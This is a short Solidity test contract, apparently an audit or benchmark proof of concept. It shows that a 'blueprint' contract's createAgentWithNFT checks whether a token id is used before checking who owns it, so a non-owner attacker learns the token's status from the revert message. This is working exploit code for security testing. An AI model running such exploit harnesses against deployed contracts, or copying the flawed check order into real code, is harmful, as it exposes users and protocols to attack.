// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_434_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address alice = address(0xA11CE);
        address mallory = address(0xBAD);
        _victim(alice);
        _attacker(mallory);
        _protocol(address(blueprint));

        nft.mint(alice, 123);

        bytes32 pid1 = keccak256("alice-project");
        vm.prank(alice);
        blueprint.createAgentWithNFT(pid1, "proposal", address(0), "url", 123);

        // Mallory owns no NFT, yet the status check fires before ownership check.
        bytes32 pid2 = keccak256("mallory-project");
        vm.prank(mallory);
        (bool ok, bytes memory ret) = address(blueprint).call(
            abi.encodeWithSignature(
                "createAgentWithNFT(bytes32,string,address,string,uint256)",
                pid2, "proposal", address(0), "url", 123
            )
        );
        assertFalse(ok, "Mallory call should revert");
        assertEq(
            keccak256(ret),
            keccak256(abi.encodeWithSignature("Error(string)", "NFT token id already used")),
            "status check must precede ownership check"
        );
    }
}
